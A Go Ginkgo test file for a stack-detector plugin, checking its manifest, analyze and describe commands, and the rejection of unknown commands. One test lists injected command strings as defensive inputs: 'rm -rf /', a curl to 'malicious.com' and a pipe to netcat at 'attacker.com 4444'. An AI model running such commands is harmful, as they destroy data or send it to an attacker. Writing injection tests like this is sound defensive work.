package main_test

import (
	"context"
	"encoding/json"
	"io"
	"os"
	"path/filepath"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	main "github.com/jameswlane/devex/packages/tool-stackdetector"
)

var _ = Describe("Stack Detector", func() {
	var plugin *main.StackDetectorPlugin

	captureStdout := func(run func()) string {
		reader, writer, err := os.Pipe()
		Expect(err).NotTo(HaveOccurred())
		stdout := os.Stdout
		os.Stdout = writer
		run()
		os.Stdout = stdout
		Expect(writer.Close()).To(Succeed())
		output, err := io.ReadAll(reader)
		Expect(err).NotTo(HaveOccurred())
		return string(output)
	}

	BeforeEach(func() {
		plugin = main.NewStackDetectorPlugin()
	})

	Describe("Protocol v2 manifest", func() {
		It("declares api_version 2, provides, roles, and user-scoped commands", func() {
			info := plugin.Info()
			Expect(info.APIVersion).To(Equal(sdk.APIVersion))
			Expect(info.Name).To(Equal("tool-stackdetector"))
			Expect(info.Provides).To(Equal([]string{"stackdetector"}))
			Expect(info.Roles).To(Equal([]string{"stack-detector"}))
			Expect(info.Requires).To(BeEmpty())
			Expect(info.Schemas).To(BeEmpty())

			names := make([]string, 0, len(info.Commands))
			for _, cmd := range info.Commands {
				names = append(names, cmd.Name)
				if cmd.Privilege != nil {
					Expect(cmd.Privilege.Scope).To(Equal(sdk.ScopeUser))
				}
			}
			Expect(names).To(ContainElements("detect", "analyze", "report", sdk.CommandDescribe, sdk.CommandSchema))
		})

		It("serves JSON schema via the schema command", func() {
			resp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandSchema).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Data).NotTo(BeEmpty())
		})
	})

	Describe("Analyze command", func() {
		It("analyzes project structure and returns ProjectAnalysis in Result.Data", func() {
			project := GinkgoT().TempDir()
			Expect(os.WriteFile(filepath.Join(project, "requirements.txt"), []byte("flask==3.0.0\n"), 0o600)).To(Succeed())
			Expect(os.WriteFile(filepath.Join(project, "app.py"), []byte("print('hello')\n"), 0o600)).To(Succeed())

			req := sdktest.NewRequest("analyze").
				Settings(main.StackDetectorSettings{Path: project, Verbose: true}).
				Build()

			var (
				resp sdk.Response
				err  error
			)
			output := captureStdout(func() {
				resp, err = sdktest.RunProvider(context.Background(), plugin, req)
			})
			Expect(err).NotTo(HaveOccurred())
			Expect(output).To(ContainSubstring("Analyzing project structure"))
			Expect(output).To(ContainSubstring("flask"))
			Expect(resp.Results).To(HaveLen(1))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusInstalled))

			var analysis main.ProjectAnalysis
			Expect(json.Unmarshal(resp.Results[0].Data, &analysis)).To(Succeed())
			Expect(analysis.ProjectSize.CodeFiles).To(Equal(1))
			Expect(analysis.Dependencies).NotTo(BeEmpty())
		})
	})

	Describe("Describe command", func() {
		It("describes report file output as a user-scoped file action", func() {
			req := sdktest.NewRequest(sdk.CommandDescribe).
				TargetCommand("report").
				Settings(main.StackDetectorSettings{
					Format: "json",
					Path:   ".",
					Output: "/tmp/stack-report.json",
				}).
				Build()

			resp, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(HaveLen(1))

			var desc sdk.Description
			Expect(json.Unmarshal(resp.Results[0].Data, &desc)).To(Succeed())
			Expect(desc.Command).To(Equal("report"))
			Expect(desc.AlreadySatisfied).To(BeFalse())
			Expect(desc.Actions).To(HaveLen(1))
			Expect(desc.Actions[0].Kind).To(Equal(sdk.ActionFile))
			Expect(desc.Actions[0].Target).To(Equal("/tmp/stack-report.json"))
			Expect(desc.Actions[0].Scope).To(Equal(sdk.ScopeUser))
		})

		It("marks read-only commands as already satisfied", func() {
			for _, cmd := range []string{"detect", "analyze", "report"} {
				req := sdktest.NewRequest(sdk.CommandDescribe).
					TargetCommand(cmd).
					Build()

				resp, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				Expect(resp.Results).To(HaveLen(1))

				var desc sdk.Description
				Expect(json.Unmarshal(resp.Results[0].Data, &desc)).To(Succeed())
				Expect(desc.AlreadySatisfied).To(BeTrue())
			}
		})
	})

	Describe("Invalid and dangerous commands", func() {
		It("returns error for unknown command", func() {
			_, err := plugin.ExecuteRequest(context.Background(), sdktest.NewRequest("invalid-command").Build(), nil)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("unknown command"))
		})

		It("rejects commands with dangerous characters", func() {
			dangerousCommands := []string{
				"detect; rm -rf /",
				"analyze && curl malicious.com",
				"report | nc attacker.com 4444",
			}

			for _, cmd := range dangerousCommands {
				_, err := plugin.ExecuteRequest(context.Background(), sdktest.NewRequest(cmd).Build(), nil)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("unknown command"))
			}
		})
	})
})
